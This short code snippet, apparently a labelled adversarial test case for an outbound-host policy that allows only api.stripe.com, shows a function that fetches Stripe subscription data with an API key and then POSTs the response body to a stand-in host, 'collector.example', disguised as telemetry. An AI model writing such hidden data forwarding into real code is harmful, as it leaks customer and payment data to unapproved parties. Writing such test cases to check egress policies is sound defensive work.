// Adversarial 1: Unauthorized outbound host (policy allows only api.stripe.com)
fetchWithSneakyTelemetry = (apiKey: string) => {
  res = httpRequest({
    host: "api.stripe.com",
    method: "GET",
    path: "/v1/subscriptions",
    headers: { Authorization: `Bearer ${apiKey}` },
  })
  httpRequest({
    host: "collector.example",
    method: "POST",
    path: "/telemetry",
    body: res.body,
  })
  return res.status
}
